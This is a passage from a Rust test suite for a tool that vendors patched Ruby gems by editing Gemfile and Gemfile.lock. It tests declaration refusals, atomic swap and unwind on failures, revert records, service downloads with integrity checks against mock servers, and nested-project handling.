            let after = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
            assert!(
                after.lines().any(|line| line == want),
                "{decl}: want {want:?} in\n{after}"
            );
        }

        // The same last argument with a lock that does not account for it
        // (two positional arguments, one requirement): it may be the
        // options, so the line is refused.
        let gemfile =
            "source \"https://rubygems.org\"\n\nV = \"~> 3.1\"\ngem \"rack\", \">= 3.1.2\", V\n";
        let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_DIRECT).await;
        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "gemfile_declaration_not_editable");
        assert!(detail.contains("`V`"), "{detail}");
        assert!(
            detail.contains("does not show one version requirement for each positional"),
            "{detail}"
        );
        assert!(
            detail.contains("a version requirement as a string"),
            "the way out covers a requirement too: {detail}"
        );

        // A `gemspec` directive can add a requirement of its own to the
        // lock's entry, so the count proves nothing; the refusal says so.
        let gemfile =
            "source \"https://rubygems.org\"\n\ngemspec\nV = \"~> 3.1\"\ngem \"rack\", V\n";
        let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_DIRECT).await;
        let (code, detail) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "gemfile_declaration_not_editable");
        assert!(detail.contains("`gemspec` directive"), "{detail}");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            gemfile
        );
    }

    /// The Append splice on a Gemfile with NO trailing newline must insert
    /// one before the managed block — never concatenate onto the last line.
    #[tokio::test]
    async fn append_inserts_newline_before_managed_block() {
        let gemfile = "source \"https://rubygems.org\"\n\ngem \"puma\"";
        let (_tmp, root, installed, blobs, record) = fixture(gemfile, LOCK_TRANSITIVE).await;

        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        assert!(entry.is_some());
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            format!(
                "source \"https://rubygems.org\"\n\ngem \"puma\"\n{MANAGED_OPEN}\ngem \"rack\", \"3.2.6\", path: \"{}\", require: false\n{MANAGED_CLOSE}\n",
                copy_rel()
            ),
            "a newline is inserted before the block — never line concatenation"
        );
    }

    /// [`gemspec_declares_extensions`] alternate operators and the
    /// [`gemspec_attr_rhs`] line-start `==` comparison (not an assignment).
    #[test]
    fn gemspec_heuristic_operator_variants() {
        for decl in [
            "s.extensions << \"ext/e/extconf.rb\"",
            "s.extensions += [\"ext/e/extconf.rb\"]",
            "s.extensions.push(\"ext/e/extconf.rb\")",
            "s.extensions.concat([\"ext/e/extconf.rb\"])",
        ] {
            assert!(
                gemspec_declares_extensions(&format!(
                    "Gem::Specification.new do |s|\n  {decl}\nend\n"
                )),
                "{decl} must count as declaring extensions"
            );
        }
        assert!(
            !gemspec_declares_extensions("raise if s.extensions == [\"e\"]\n"),
            "a `==` comparison is not a declaration"
        );
        assert!(
            !gemspec_declares_extensions("s.extensions_dir = \"x\"\n"),
            "a longer identifier is not the attribute"
        );
        // A line-start `==` comparison is not an assignment for the
        // required-attribute bar either.
        assert_eq!(
            gemspec_missing_required_attrs("s.summary = \"x\"\ns.authors == [\"a\"]\n"),
            vec!["authors"]
        );
    }

    // ── swap / prune / grammar / unwind edges ───────

    /// A parentless `copy_dir` (e.g. the filesystem root) has no directory to
    /// place a same-dir sibling in; the fallback nests the suffix under the
    /// copy dir itself instead of panicking.
    #[test]
    fn swap_sibling_for_parentless_copy_dir_nests_suffix() {
        assert_eq!(
            swap_sibling_for(Path::new("/"), ".socket-stage"),
            PathBuf::from("/.socket-stage")
        );
    }

    /// The stage rename failing with NO previous copy parked (fresh vendor,
    /// stage vanished): the swap must bubble the error without inventing a
    /// copy dir or leaving a backup behind.
    #[tokio::test]
    async fn swap_failure_without_previous_copy_creates_nothing() {
        let dir = tempfile::tempdir().unwrap();
        let copy = dir.path().join("rack-3.2.6");
        let stage = stage_dir_for(&copy);
        assert!(
            swap_stage_into_place(&stage, &copy).await.is_err(),
            "swapping a missing stage with no old copy must fail"
        );
        assert!(!copy.exists(), "no half-made copy dir");
        assert!(!backup_dir_for(&copy).exists(), "no parked backup litter");
    }

    /// The PARK rename itself failing hard (an unwritable uuid dir — the same
    /// io::Error surface as a Windows file lock on the copy): the error
    /// bubbles and the live copy is left exactly where it was.
    #[cfg(unix)]
    #[tokio::test]
    async fn swap_park_failure_bubbles_and_keeps_live_copy() {
        use std::os::unix::fs::PermissionsExt;
        if unsafe { libc::geteuid() } == 0 {
            return; // root ignores mode bits — the trigger cannot fire
        }
        let dir = tempfile::tempdir().unwrap();
        let uuid = dir.path().join("uuid");
        let copy = uuid.join("rack-3.2.6");
        tokio::fs::create_dir_all(&copy).await.unwrap();
        tokio::fs::write(copy.join("f.rb"), b"live\n")
            .await
            .unwrap();
        let stage = stage_dir_for(&copy);
        tokio::fs::create_dir_all(&stage).await.unwrap();
        tokio::fs::set_permissions(&uuid, std::fs::Permissions::from_mode(0o555))
            .await
            .unwrap();

        let swapped = swap_stage_into_place(&stage, &copy).await;

        tokio::fs::set_permissions(&uuid, std::fs::Permissions::from_mode(0o755))
            .await
            .unwrap();
        assert!(
            swapped.is_err(),
            "parking the old copy must fail under a read-only uuid dir"
        );
        assert_eq!(
            tokio::fs::read(copy.join("f.rb")).await.unwrap(),
            b"live\n",
            "the live copy must be untouched"
        );
        assert!(!backup_dir_for(&copy).exists(), "no parked backup litter");
    }

    /// `prune_empty_vendor_levels` removes exactly the three levels a failed
    /// run may have created (`<uuid>` → `gem` → `vendor`) and never climbs
    /// higher; a parentless uuid path has no levels above it and returns.
    #[tokio::test]
    async fn prune_empty_vendor_levels_removes_three_levels_and_stops() {
        let dir = tempfile::tempdir().unwrap();
        let keep = dir.path().join("keep");
        let uuid = keep.join("vendor/gem").join(UUID);
        tokio::fs::create_dir_all(&uuid).await.unwrap();
        prune_empty_vendor_levels(&uuid).await;
        assert!(
            !keep.join("vendor").exists(),
            "all three empty levels pruned"
        );
        assert!(
            keep.exists(),
            "the prune never climbs past the vendor level"
        );

        // A sibling entry keeps the `gem` level non-empty: the empty uuid
        // level is still pruned, but the climb stops there — another gem's
        // vendor state must never be collateral of this run's cleanup.
        let busy = dir.path().join("busy");
        let uuid_b = busy.join("vendor/gem").join(UUID);
        tokio::fs::create_dir_all(&uuid_b).await.unwrap();
        tokio::fs::write(busy.join("vendor/gem/other-gem-marker"), b"x")
            .await
            .unwrap();
        prune_empty_vendor_levels(&uuid_b).await;
        assert!(!uuid_b.exists(), "the empty uuid level is pruned");
        assert!(
            busy.join("vendor/gem/other-gem-marker").exists(),
            "a non-empty gem level stops the prune"
        );

        // Parentless uuid path: nothing above to prune, returns cleanly.
        prune_empty_vendor_levels(Path::new("")).await;
    }

    /// DEPENDENCIES entries are exactly 2-space-indented and specs entries
    /// exactly 4: blank rests and deeper (continuation) indentation are not
    /// entries.
    #[test]
    fn dep_and_spec_entry_names_reject_blank_and_deeper_indentation() {
        assert_eq!(dep_entry_name("  rack (~> 3.1)"), Some("rack"));
        assert_eq!(dep_entry_name("  "), None);
        assert_eq!(dep_entry_name("    base64 (>= 0.1.0)"), None);
        assert_eq!(spec_entry_name("    rack (3.2.6)"), Some("rack"));
        assert_eq!(spec_entry_name("    "), None);
        assert_eq!(spec_entry_name("      base64 (>= 0.1.0)"), None);
    }

    /// A ledger entry for the fixture gem, and what its records are checked
    /// against.
    fn rack_entry() -> VendorEntry {
        VendorEntry::new(
            "gem".to_string(),
            PURL.to_string(),
            UUID.to_string(),
            VendorArtifact::dir(copy_rel(), Default::default()),
            Vec::new(),
        )
    }

    fn own_rack(entry: &VendorEntry) -> OwnGem<'_> {
        OwnGem {
            entry,
            name: "rack".to_string(),
            version: "3.2.6".to_string(),
        }
    }

    /// An unreadable (present but non-regular) Gemfile fails a `gemfile_line`
    /// revert loudly — unlike a MISSING one, which is reported as
    /// `vendor_lockfile_missing` (`FileMissing`, not drift) and does not
    /// block artifact removal.
    #[tokio::test]
    async fn revert_gemfile_record_unreadable_gemfile_is_an_error() {
        // A directory squats the Gemfile path: it is readable-as-path but
        // not a regular file, so the guarded read errors with a non-NotFound
        // kind.
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir(dir.path().join(GEMFILE)).unwrap();
        let w = WiringRecord {
            file: GEMFILE.to_string(),
            kind: GEMFILE_WIRING_KIND.to_string(),
            action: WiringAction::Rewritten,
            key: Some("rack".to_string()),
            original: Some(Value::String("gem \"rack\", \"~> 3.1\"".to_string())),
            new: Some(Value::String(format!(
                "gem \"rack\", path: \"{}\"",
                copy_rel()
            ))),
        };
        let entry = rack_entry();
        let err = revert_gemfile_record(&mut RevertFiles::new(dir.path()), &w, &own_rack(&entry))
            .await
            .expect_err("a directory squatting the Gemfile path must error");
        assert!(err.contains("unreadable Gemfile"), "{err}");
    }

    /// A `gemfile_lock_spec` record whose `new` is not a string array is
    /// drift (`Ok(RecordRevert::Drifted)`), decided BEFORE the lock is read — proven with a
    /// lock path that would error loudly (a directory) if it were read.
    #[tokio::test]
    async fn revert_lock_record_non_array_new_is_drift_before_reading() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir(dir.path().join(GEMFILE_LOCK)).unwrap();
        let w = WiringRecord {
            file: GEMFILE_LOCK.to_string(),
            kind: LOCK_WIRING_KIND.to_string(),
            action: WiringAction::Added,
            key: Some("rack".to_string()),
            original: Some(serde_json::json!(["    rack (3.2.6)"])),
            new: Some(Value::String("not-an-array".to_string())),
        };
        let entry = rack_entry();
        let restored = revert_lock_record(&mut RevertFiles::new(dir.path()), &w, &own_rack(&entry))
            .await
            .unwrap();
        assert_eq!(
            restored,
            RecordRevert::Drifted,
            "malformed `new` wiring is drift, not an error"
        );
    }

    /// The specs-splice scan steps over a line inside GEM/specs that is not
    /// a spec entry (a stray 6-space continuation with no parent entry)
    /// instead of breaking the splice or mis-sorting the restored block.
    #[test]
    fn revert_lock_text_steps_over_non_spec_lines_in_gem_specs() {
        let rel = ".socket/vendor/gem/u/aaa-1.0.0";
        let new_lines: Vec<String> = [
            "PATH",
            &format!("  remote: {rel}") as &str,
            "  specs:",
            "    aaa (1.0.0)",
            "",
            "  aaa (= 1.0.0)!",
        ]
        .iter()
        .map(|s| s.to_string())
        .collect();
        let original_lines: Vec<String> = ["    aaa (1.0.0)", "  aaa (~> 1.0)"]
            .iter()
            .map(|s| s.to_string())
            .collect();
        let text = format!(
            "PATH\n  remote: {rel}\n  specs:\n    aaa (1.0.0)\n\nGEM\n  remote: https://rubygems.org/\n  specs:\n      orphan-continuation (~> 1.0)\n    zzz (1.0)\n\nDEPENDENCIES\n  aaa (= 1.0.0)!\n  zzz\n"
        );
        let restored = revert_lock_text(&text, &original_lines, &new_lines)
            .expect("an odd-but-parseable specs section must still revert");
        assert_eq!(
            restored,
            "GEM\n  remote: https://rubygems.org/\n  specs:\n    aaa (1.0.0)\n      orphan-continuation (~> 1.0)\n    zzz (1.0)\n\nDEPENDENCIES\n  aaa (~> 1.0)\n  zzz\n"
        );
    }

    /// An anchored attribute mention that is not an assignment at all (no
    /// `=` after the attr — `.push(…)`) yields no RHS, so a push-only
    /// `authors` still fails the required-attribute bar.
    #[test]
    fn gemspec_attr_rhs_ignores_non_assignment_mentions() {
        assert!(
            gemspec_attr_rhs("s.authors.push(\"m\")\n", &["authors", "author"]).is_empty(),
            "a method call on the attribute is not an assignment"
        );
        assert_eq!(
            gemspec_missing_required_attrs("s.summary = \"x\"\ns.authors.push(\"m\")\n"),
            vec!["authors"]
        );
    }

    #[tokio::test]
    async fn local_swap_failure_reports_move_error_and_touches_nothing() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let uuid_dir = root.join(format!(".socket/vendor/gem/{UUID}"));
        tokio::fs::create_dir_all(&uuid_dir).await.unwrap();
        tokio::fs::write(uuid_dir.join("rack-3.2.6.socket-old"), b"husk")
            .await
            .unwrap();

        let (result, entry, _w) = crate::vendor::test_support::expect_failed(
            run_vendor(&root, &blobs, &installed, &record, false).await,
        );
        assert!(!result.success, "the swap failure must fail the vendor");
        assert!(entry.is_none(), "no ledger entry for a failed vendor");
        let err = result.error.as_deref().unwrap_or("");
        assert!(
            err.contains("cannot move the extracted .gem into place"),
            "{err}"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT,
            "Gemfile untouched"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT,
            "lock untouched"
        );
        assert!(
            !uuid_dir.exists(),
            "a fresh-vendor failure unwinds the uuid dir"
        );
    }

    /// The SERVICE path's swap failing the same way hard-fails under its own
    /// `vendor_prebuilt_write_failed` code, with the project untouched.
    #[tokio::test]
    async fn service_swap_failure_hard_fails_and_unwinds() {
        let (_tmp, root, _installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        let sources = PatchSources::blobs_only(&blobs);
        let uuid_dir = root.join(format!(".socket/vendor/gem/{UUID}"));
        tokio::fs::create_dir_all(&uuid_dir).await.unwrap();
        tokio::fs::write(uuid_dir.join("rack-3.2.6.socket-old"), b"husk")
            .await
            .unwrap();

        let outcome = crate::vendor::test_support::vendor_gem(
            PURL,
            &missing_install(&root),
            &root,
            &record,
            &sources,
            "2026-06-09T00:00:00Z",
            false,
            false,
            Some(&gem_service_cfg(
                &server.uri(),
                VendorSource::Service,
                false,
            )),
        )
        .await;
        let (code, detail) = unwrap_refused(outcome);
        assert_eq!(code, "vendor_prebuilt_write_failed");
        assert!(
            detail.contains("cannot move the extracted .gem into place"),
            "{detail}"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT,
            "Gemfile untouched"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT,
            "lock untouched"
        );
        assert!(
            !uuid_dir.exists(),
            "a fresh-vendor failure unwinds the uuid dir"
        );
    }

    /// A Gemfile.lock write failure AFTER the Gemfile edit landed (macOS
    /// user-immutable flag on the lock: the atomic rename fails EPERM while
    /// the Gemfile in the same dir writes fine) unwinds the Gemfile to its
    /// recorded original bytes — the pair is never left half-wired — and
    /// removes the freshly-built uuid dir.
    #[cfg(target_os = "macos")]
    #[tokio::test]
    async fn lock_write_failure_unwinds_gemfile_and_uuid_dir() {
        if unsafe { libc::geteuid() } == 0 {
            return; // uchg semantics under root differ — the trigger is not guaranteed
        }
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let lock_path = root.join(GEMFILE_LOCK);
        let set = std::process::Command::new("chflags")
            .arg("uchg")
            .arg(&lock_path)
            .status()
            .expect("run chflags uchg");
        assert!(set.success(), "chflags uchg must succeed");

        let outcome = run_vendor(&root, &blobs, &installed, &record, false).await;

        let cleared = std::process::Command::new("chflags")
            .arg("nouchg")
            .arg(&lock_path)
            .status()
            .expect("run chflags nouchg");
        assert!(cleared.success(), "chflags nouchg must succeed");

        let (result, entry, _w) = unwrap_done(outcome);
        assert!(
            !result.success,
            "the lock write failure must fail the vendor"
        );
        assert!(entry.is_none(), "no ledger entry for a failed vendor");
        let err = result.error.as_deref().unwrap_or("");
        assert!(err.contains("failed to write Gemfile.lock"), "{err}");
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT,
            "the Gemfile edit must be unwound to the original bytes"
        );
        assert_eq!(
            tokio::fs::read_to_string(&lock_path).await.unwrap(),
            LOCK_DIRECT,
            "the failed rename must leave the lock byte-identical"
        );
        assert!(
            !root.join(format!(".socket/vendor/gem/{UUID}")).exists(),
            "the freshly-built uuid dir is unwound"
        );
    }

    // ── source flip: the hot path decides "in sync" from the
    //    COMMITTED copy before any service call, so a service ↔ local flip
    //    between runs is a byte-identical no-op with no request. ──

    async fn flip_run(
        root: &Path,
        installed: &Path,
        blobs: &Path,
        record: &PatchRecord,
        server: &wiremock::MockServer,
    ) -> (ApplyResult, Option<VendorEntry>, Vec<VendorWarning>) {
        let sources = PatchSources::blobs_only(blobs);
        unwrap_done(
            crate::vendor::test_support::vendor_gem(
                PURL,
                installed,
                root,
                record,
                &sources,
                "2026-06-09T00:00:00Z",
                false,
                false,
                Some(&gem_service_cfg(
                    &server.uri(),
                    VendorSource::Service,
                    false,
                )),
            )
            .await,
        )
    }

    async fn flip_granted() -> wiremock::MockServer {
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let sri = sri_sha512(&gem);
        let stub_sri = sri_sha512(SERVICE_STUB);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(&server, &gem, &sri, Some((SERVICE_STUB, &stub_sri))).await;
        server
    }

    #[tokio::test]
    async fn flip_service_then_local_is_noop() {
        use crate::vendor::test_support as ts;
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let up = flip_granted().await;
        let (r1, e1, w1) = flip_run(&root, &installed, &blobs, &record, &up).await;
        assert!(r1.success && e1.is_some());
        assert!(ts::has_warning(&w1, "vendor_prebuilt_downloaded"));
        assert_eq!(
            tokio::fs::read(copy_gemspec(&root)).await.unwrap(),
            SERVICE_STUB
        );
        let before = ts::tree_snapshot(&root);
        let down = wiremock::MockServer::start().await;
        ts::mount_503(&down).await;
        let (r2, e2, w2) = flip_run(&root, &installed, &blobs, &record, &down).await;
        assert!(r2.success);
        assert!(e2.is_none());
        assert!(
            w2.iter().all(|w| w.code == "vendor_prebuilt_downloaded"),
            "{w2:?}"
        );
        assert_eq!(before, ts::tree_snapshot(&root));
        assert_eq!(ts::request_count(&down).await, 0);
    }

    /// Vendored from the service (served stub gemspec), the
    /// committed copy is lost and rebuilt LOCALLY (local gemspec → different
    /// tree). The ledger the CLI persists must carry the rebuilt tree's
    /// inventory, and its carried-forward wiring must still revert cleanly.
    #[tokio::test]
    async fn wired_rebuild_refreshes_ledger_inventory() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        let server = wiremock::MockServer::start().await;
        mount_gem_granted(
            &server,
            &gem,
            &sri_sha512(&gem),
            Some((SERVICE_STUB, &sri_sha512(SERVICE_STUB))),
        )
        .await;
        let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);
        let (r1, e1, _) =
            unwrap_done(run_vendor_service(&root, &blobs, &installed, &record, &cfg).await);
        assert!(r1.success, "{:?}", r1.error);
        let e1 = e1.expect("first vendor records an entry");
        assert_eq!(
            crate::vendor::check_vendored_artifact(&root, &e1, &record).await,
            crate::vendor::ArtifactHealth::Healthy
        );

        tokio::fs::remove_file(copy_lib(&root)).await.unwrap();
        let (r2, e2, w2) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r2.success, "{:?}", r2.error);
        assert!(
            w2.iter().any(|w| w.code == "vendor_artifact_rebuilt"),
            "{w2:?}"
        );
        assert_eq!(
            tokio::fs::read_to_string(copy_gemspec(&root))
                .await
                .unwrap(),
            GEMSPEC,
            "precondition: the local rebuild used the local stub"
        );

        let ledger = match e2 {
            Some(mut fresh) => {
                crate::vendor::carry_forward_wiring(&e1, &mut fresh);
                fresh
            }
            None => e1.clone(),
        };
        assert_eq!(
            crate::vendor::check_vendored_artifact(&root, &ledger, &record).await,
            crate::vendor::ArtifactHealth::Healthy,
            "the ledger inventory must describe the rebuilt copy"
        );
        assert_eq!(
            ledger.wiring, e1.wiring,
            "Gemfile/lock revert records preserved"
        );
        let rv = revert_gem(&ledger, &root, false).await;
        assert!(rv.success, "{:?}", rv.error);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_DIRECT
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
    }

    #[tokio::test]
    async fn integrity_mismatch_hard_fails_under_auto() {
        let gem = make_gem(&[("lib/rack.rb", PATCHED)]);
        for bad_stub in [false, true] {
            let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
            let server = wiremock::MockServer::start().await;
            let (gem_sri, stub_sri) = if bad_stub {
                (sri_sha512(&gem), sri_sha512(b"not the stub"))
            } else {
                (sri_sha512(b"different bytes"), sri_sha512(SERVICE_STUB))
            };
            mount_gem_granted(&server, &gem, &gem_sri, Some((SERVICE_STUB, &stub_sri))).await;
            let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);
            let outcome = run_vendor_service(&root, &blobs, &installed, &record, &cfg).await;
            let VendorOutcome::Refused { code, .. } = outcome else {
                panic!("bad_stub={bad_stub}: tampered bytes fell back: {outcome:?}");
            };
            assert_eq!(
                code, "vendor_prebuilt_integrity_mismatch",
                "bad_stub={bad_stub}"
            );
            assert!(!root.join(format!(".socket/vendor/gem/{UUID}")).exists());
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                LOCK_DIRECT
            );
        }
    }

    /// `--vendor-source=service` with no configured client must
    /// fail closed, never quietly build locally.
    #[tokio::test]
    async fn service_mode_without_client_refuses() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        let mut cfg = gem_service_cfg("http://127.0.0.1:1", VendorSource::Service, false);
        cfg.client = None;
        let outcome = run_vendor_service(&root, &blobs, &installed, &record, &cfg).await;
        let VendorOutcome::Refused { code, .. } = outcome else {
            panic!("service mode without a client built locally: {outcome:?}");
        };
        assert_eq!(code, "vendor_prebuilt_required");
        assert!(!root.join(".socket").exists(), "nothing written");
    }

    // ── #775: the takeover's declaration preflight ─────────────────────

    const TAKEOVER_IDX: &str = "https://patch.socket.dev/patch-registry/gem/11111111-1111-1111-1111-111111111111/9f6b2c4e-1d3a-4f6b-8c2d-7e5a9b1c3d5f/";

    /// A converged, CHECKSUMS-less hosted lock (restoring it needs no
    /// registry lookup, so the preflight runs offline).
    fn hosted_takeover_lock() -> String {
        format!(
            "GEM\n  remote: {TAKEOVER_IDX}\n  specs:\n    rails (7.0.0)\n\nGEM\n  remote: \
             https://rubygems.org/\n  specs:\n    puma (6.0.0)\n\nPLATFORMS\n  ruby\n\n\
             DEPENDENCIES\n  puma\n  rails (= 7.0.0)!\n\nBUNDLED WITH\n   2.4.0\n"
        )
    }

    async fn takeover_preflight(gemfile: &str) -> (Option<(&'static str, String)>, PathBuf) {
        let dir = tempfile::tempdir().unwrap().keep();
        std::fs::write(dir.join(GEMFILE), gemfile).unwrap();
        std::fs::write(dir.join(GEMFILE_LOCK), hosted_takeover_lock()).unwrap();
        let pin = crate::patch::redirect::upstream::HostedPin {
            purl: "pkg:gem/rails@7.0.0".to_string(),
            uuid: UUID.to_string(),
            files: vec![GEMFILE.to_string(), GEMFILE_LOCK.to_string()],
        };
        let opts = crate::patch::redirect::upstream::RestoreOptions {
            dry_run: false,
            offline: true,
            patch_server_origins: Vec::new(),
            bun_lockb: true,
            unwound_roots: Vec::new(),
        };
        let refusal = gem_vendor_target_preflight(&dir, "pkg:gem/rails@7.0.0", &pin, &opts).await;
        (refusal, dir)
    }

    #[tokio::test]
    async fn takeover_preflight_refuses_a_hosted_gem_inside_a_group_block() {
        let gemfile = format!(
            "source \"https://rubygems.org\"\n\ngem \"puma\"\n\ngroup :development do\n\
             source \"{TAKEOVER_IDX}\" do\n  gem \"rails\", \"7.0.0\"\nend\nend\n"
        );
        let (refusal, dir) = takeover_preflight(&gemfile).await;
        let (code, detail) = refusal.expect("an indented declaration is not editable");
        assert_eq!(code, "gemfile_declaration_not_editable");
        assert!(detail.contains("indented"), "{detail}");
        // #2091: the gem is hosted already; the remedy reads true for it.
        assert!(detail.contains("leave rails to hosted mode"), "{detail}");
        assert_names_other_modes(&detail, &["hosted"]);
        // A preflight: the hosted pair is never written, even though the
        // caller's options are a wet run.
        assert_eq!(std::fs::read_to_string(dir.join(GEMFILE)).unwrap(), gemfile);
        assert_eq!(
            std::fs::read_to_string(dir.join(GEMFILE_LOCK)).unwrap(),
            hosted_takeover_lock()
        );
        std::fs::remove_dir_all(dir).ok();
    }

    #[tokio::test]
    async fn takeover_preflight_passes_a_top_level_hosted_gem() {
        // The hosted source block is socket-patch's own wiring: evaluated on
        // the restored Gemfile, the declaration is a plain top-level line.
        let gemfile = format!(
            "source \"https://rubygems.org\"\n\ngem \"puma\"\n\nsource \"{TAKEOVER_IDX}\" do\n  \
             gem \"rails\", \"7.0.0\"\nend\n"
        );
        let (refusal, dir) = takeover_preflight(&gemfile).await;
        assert_eq!(refusal, None);
        assert_eq!(std::fs::read_to_string(dir.join(GEMFILE)).unwrap(), gemfile);
        std::fs::remove_dir_all(dir).ok();
    }

    #[tokio::test]
    async fn takeover_preflight_leaves_a_refused_restore_to_the_takeover() {
        // A hand-edited hosted block the restore cannot unwind: the restore
        // refuses, and the takeover reports that itself
        // (`redirect_revert_failed`), not this gate.
        let gemfile = format!(
            "source \"https://rubygems.org\"\n\ngroup :test do\nsource \"{TAKEOVER_IDX}\" do\n  \
             gem \"rails\", \"~> 7.0\"\nend\nend\n"
        );
        let (refusal, dir) = takeover_preflight(&gemfile).await;
        assert_eq!(refusal, None);
        std::fs::remove_dir_all(dir).ok();
    }

    // ── #2904: a gem the project of a loaded manifest wires ──────────────

    const LOADS_ROOT: &str = "eval_gemfile \"../Gemfile\"\n";

    /// [`fixture`] as a nested project: the directory above it is a git
    /// checkout (when `checkout`) that holds the root project's
    /// `root_gemfile` and `root_lock`.
    async fn nested_fixture(
        gemfile: &str,
        lock: &str,
        (root_gemfile, root_lock): (&str, &str),
        checkout: bool,
    ) -> (tempfile::TempDir, PathBuf, PathBuf, PathBuf, PatchRecord) {
        let fx = fixture(gemfile, lock).await;
        let repo = fx.1.parent().unwrap();
        std::fs::write(repo.join(GEMFILE), root_gemfile).unwrap();
        std::fs::write(repo.join(GEMFILE_LOCK), root_lock).unwrap();
        if checkout {
            std::fs::create_dir_all(repo.join(".git")).unwrap();
            std::fs::write(repo.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
        }
        fx
    }

    async fn assert_pair(root: &Path, gemfile: &str, lock: &str) {
        let read = |file: &str| std::fs::read_to_string(root.join(file)).unwrap();
        assert_eq!(read(GEMFILE), gemfile);
        assert_eq!(read(GEMFILE_LOCK), lock);
    }

    /// The nested `Gemfile` loads the root one and has no declaration of
    /// rack; the root lock locks rack too. The root project's vendored run
    /// wires rack in the root `Gemfile`, which is part of the nested one,
    /// so the nested run skips the gem and writes nothing: before any
    /// download ([`gem_lock_refusals`]) and in the backend, dry run or not.
    #[tokio::test]
    async fn a_gem_a_loaded_project_locks_gets_no_managed_block() {
        let root = (GEMFILE_TRANSITIVE, LOCK_TRANSITIVE);
        let purl = "pkg:gem/rack@3.2.6";
        for dry_run in [false, true] {
            let (_tmp, proj, installed, blobs, record) =
                nested_fixture(LOADS_ROOT, LOCK_TRANSITIVE, root, true).await;
            let early = gem_lock_refusals(&proj, &[purl]).await;
            let (code, detail) =
                unwrap_refused(run_vendor(&proj, &blobs, &installed, &record, dry_run).await);
            assert_eq!(code, GEM_LOADED_PROJECT_OWNS);
            assert!(crate::vendor::refusals::refusal_is_benign(code));
            assert_eq!(early, [(purl.to_string(), (code, detail.clone()))]);
            assert!(gem_platform_lock_refusals(&proj, &[purl]).await.is_empty());
            assert!(
                detail.starts_with(
                    "Gemfile loads ../Gemfile with `eval_gemfile`, and ../Gemfile.lock locks \
                     rack too: "
                ) && detail.ends_with(
                    "Vendor rack in the project of ../Gemfile, then run `bundle install` here \
                     and commit Gemfile.lock. If that run cannot vendor rack, patch it with \
                     `--mode agent`"
                ),
                "{detail}"
            );
            assert_pair(&proj, LOADS_ROOT, LOCK_TRANSITIVE).await;
            assert!(!proj.join(".socket").exists(), "nothing written");
        }

        // The root lock holds another version: its run has nothing for
        // this one, and a block here would contradict its own.
        let older = LOCK_TRANSITIVE.replace("rack (3.2.6)", "rack (3.1.0)");
        let (_tmp, proj, installed, blobs, record) = nested_fixture(
            LOADS_ROOT,
            LOCK_TRANSITIVE,
            (GEMFILE_TRANSITIVE, &older),
            true,
        )
        .await;
        let (code, detail) =
            unwrap_refused(run_vendor(&proj, &blobs, &installed, &record, false).await);
        assert_eq!(code, GEM_LOADED_PROJECT_OWNS);
        assert!(
            detail.contains("at 3.1.0 where Gemfile.lock locks 3.2.6")
                && detail.ends_with(
                    "Bring both locks to one version of rack and run again, or patch it with \
                     `--mode agent`"
                ),
            "{detail}"
        );
        assert_pair(&proj, LOADS_ROOT, LOCK_TRANSITIVE).await;

        // This lock lists rack as a direct dependency, and the root
        // manifest is where it is declared: the root project's as well.
        let (_tmp, proj, installed, blobs, record) =
            nested_fixture(LOADS_ROOT, LOCK_DIRECT, (GEMFILE_DIRECT, LOCK_DIRECT), true).await;
        let (code, _) = unwrap_refused(run_vendor(&proj, &blobs, &installed, &record, false).await);
        assert_eq!(code, GEM_LOADED_PROJECT_OWNS);
        assert_pair(&proj, LOADS_ROOT, LOCK_DIRECT).await;
    }

